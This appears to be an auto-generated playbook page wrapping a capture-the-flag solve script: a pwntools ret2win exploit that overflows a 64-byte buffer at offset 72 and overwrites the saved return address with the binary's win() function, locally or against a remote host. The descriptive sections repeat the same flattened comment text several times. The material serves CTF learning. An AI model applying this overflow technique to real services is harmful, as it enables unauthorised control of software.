# src

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-2AFCA01240468978`
> Repository: turan-sec/cyberhackconf-2026-writeups
> Original path: pwn/greetbot/src/solve.py
> Source: https://github.com/turan-sec/cyberhackconf-2026-writeups/blob/dfe53e6f25be99e66c21152e77343fad0cd1f590/pwn/greetbot/src/solve.py
> License: not stated
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `mitigations`
**Platform:** Unknown
**Difficulty:** 

## Description

!/usr/bin/env python3 solve.py — ret2win exploit Usage: Local:  python3 solve.py LOCAL Remote: python3 solve.py REMOTE   ── Binary context ───────────────────────────────────────────────────────────── ── Addresses ────────────────────────────────────────────────────────────────── ── Offset calculation ───────────────────────────────────────────────────────── vuln(): sub $0x40, %rsp  → buf is 64 bytes buf[64] + saved RBP[8] = 72 bytes before saved RIP ── Connect ─────────────────────────────────────────────────────────────────────

## Concept

!/usr/bin/env python3 solve.py — ret2win exploit Usage: Local:  python3 solve.py LOCAL Remote: python3 solve.py REMOTE   ── Binary context ───────────────────────────────────────────────────────────── ── Addresses ────────────────────────────────────────────────────────────────── ── Offset calculation ───────────────────────────────────────────────────────── vuln(): sub $0x40, %rsp  → buf is 64 bytes buf[64] + saved RBP[8] = 72 bytes before saved RIP ── Connect ─────────────────────────────────────────────────────────────────────

## Objective

Use the documented src script when the same challenge pattern appears.

## Validation Notes

Script was parsed but not executed. Dynamic validation requires an authorized challenge environment.

## Indicators

- src
- binary_exploitation
- Python

## Tools

python, pwntools, checksec

## Phases

### analysis: Review the documented script

!/usr/bin/env python3 solve.py — ret2win exploit Usage: Local:  python3 solve.py LOCAL Remote: python3 solve.py REMOTE   ── Binary context ───────────────────────────────────────────────────────────── ── Addresses ────────────────────────────────────────────────────────────────── ── Offset calculation ───────────────────────────────────────────────────────── vuln(): sub $0x40, %rsp  → buf is 64 bytes buf[64] + saved RBP[8] = 72 bytes before saved RIP ── Connect ─────────────────────────────────────────────────────────────────────

**Expected:** The script's inputs and assumptions match the target.

### exploitation: src

Run the documented src script with challenge-specific values.

```python
#!/usr/bin/env python3
# solve.py — ret2win exploit
# Usage:
#   Local:  python3 solve.py LOCAL
#   Remote: python3 solve.py REMOTE  
import sys as _sys; _argv = _sys.argv[:]  # capture before pwntools import
from pwn import *

# ── Binary context ─────────────────────────────────────────────────────────────
context.binary = elf = ELF('./ret2win', checksec=False)
context.arch    = 'amd64'

# ── Addresses ──────────────────────────────────────────────────────────────────
WIN    = elf.symbols['win']    # 0x401186  (fixed — no PIE)
RET    = 0x401016              # `ret` gadget — for stack realignment if ever needed

# ── Offset calculation ─────────────────────────────────────────────────────────
# vuln():
#   sub $0x40, %rsp  → buf is 64 bytes
#   buf[64] + saved RBP[8] = 72 bytes before saved RIP
OFFSET = 72

# ── Connect ─────────────────────────────────────────────────────────────────────
if len(_argv) > 1 and _argv[1] == 'REMOTE':
    host = _argv[2] if len(_argv) > 2 else '127.0.0.1'
    port = int(_argv[3]) if len(_argv) > 3 else 4444
    p = remote(host, port)
else:
    p = process('./ret2win')

# ── Build payload ───────────────────────────────────────────────────────────────
payload  = b'A' * OFFSET
payload += p64(WIN)
# Note: if fopen() crashes due to SSE/MOVAPS alignment, prepend p64(RET):
#   payload += p64(RET) + p64(WIN)

# ── Send & receive ──────────────────────────────────────────────────────────────
p.recvuntil(b'Enter your name: ')
p.send(payload)
print(p.recvall().decode(errors='replace'))
```

**Expected:** The script produces the documented output or exploit result.

## Source

- Repository: `turan-sec/cyberhackconf-2026-writeups`
- Path: `pwn/greetbot/src/solve.py`
- Commit: `dfe53e6f25be99e66c21152e77343fad0cd1f590`
- URL: https://github.com/turan-sec/cyberhackconf-2026-writeups/blob/dfe53e6f25be99e66c21152e77343fad0cd1f590/pwn/greetbot/src/solve.py

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
